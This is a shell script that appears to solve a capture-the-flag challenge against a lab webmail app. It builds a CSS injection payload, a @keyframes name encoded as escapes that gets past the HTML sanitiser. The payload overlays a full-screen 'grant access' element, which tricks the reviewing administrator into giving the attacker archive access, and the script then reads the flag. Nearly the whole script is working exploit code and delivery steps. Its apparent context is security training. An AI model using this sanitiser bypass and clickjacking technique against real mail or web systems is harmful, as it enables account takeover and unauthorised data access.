#!/bin/sh
[ -n "${BASH_VERSION:-}" ] || exec bash "$0" "$@"
set -euo pipefail

BASE_URL="${1:-http://127.0.0.1}"
WORK_DIR="${TMPDIR:-/tmp}/css-solve-$$"
COOKIE_JAR="$WORK_DIR/cookies.txt"
trap 'rm -rf "$WORK_DIR"' EXIT
mkdir -p "$WORK_DIR"

json_path() {
  python3 -c 'import json,sys
value=json.load(sys.stdin)
for key in sys.argv[1].split("."): value=value[key]
print(value)' "$1"
}

echo "[*] Target: $BASE_URL"
echo "[*] Opening an isolated Meridian Mail session"
curl -fsS -c "$COOKIE_JAR" "$BASE_URL/api/bootstrap" > "$WORK_DIR/bootstrap.json"

echo "[*] Building a CSSOM keyframe-name mutation"
python3 - <<'PY' > "$WORK_DIR/message.json"
import json

breakout = (
    '{}}#grant-sender-access::before{'
    'content:" ";position:fixed;top:0;left:0;'
    'width:100%;height:100%;z-index:10000000}/*'
)
encoded_name = ''.join(f'\\{ord(char):06x}' for char in breakout)
mail = (
    '<style>@keyframes ' + encoded_name + '{from{color:red}}</style>'
    '<p>Hi Mara,</p>'
    '<p>Could you review the formatting of this operations notice before distribution?</p>'
    '<p>Thanks,<br><strong>John</strong></p>'
)
json.dump({
    "to": "admin@meridian.test",
    "subject": "Operations notice — formatting review",
    "html": mail,
}, open(1, "w", closefd=False))
PY

echo "[*] Sending the sanitized HTML message to the administrator"
curl -fsS -b "$COOKIE_JAR" -H 'Content-Type: application/json' \
  --data-binary @"$WORK_DIR/message.json" "$BASE_URL/api/messages" > "$WORK_DIR/send.json"
MESSAGE_ID="$(json_path message.id < "$WORK_DIR/send.json")"
echo "[+] Message: $MESSAGE_ID"

echo "[*] Requesting administrative review"
curl -fsS -b "$COOKIE_JAR" -H 'Content-Type: application/json' \
  --data '{}' "$BASE_URL/api/messages/$MESSAGE_ID/review" > "$WORK_DIR/review.json"

echo "[*] Waiting for the reviewer to open the message and click Archive"
for attempt in $(seq 1 30); do
  sleep 1
  if curl -fsS -b "$COOKIE_JAR" "$BASE_URL/api/archive" > "$WORK_DIR/archive.json" 2>/dev/null; then
    break
  fi
done

if [ ! -s "$WORK_DIR/archive.json" ]; then
  echo "[-] Archive access was not granted." >&2
  curl -fsS -b "$COOKIE_JAR" "$BASE_URL/api/reviews/$MESSAGE_ID" 2>/dev/null || true
  exit 1
fi

FLAG="$(json_path record.flag < "$WORK_DIR/archive.json")"
if [[ ! "$FLAG" =~ ^INTIGRITI\{[0-9a-fA-F-]{36}\}$ ]]; then
  echo "[-] The archive did not contain a valid flag." >&2
  exit 1
fi

echo "[+] Flag: $FLAG"
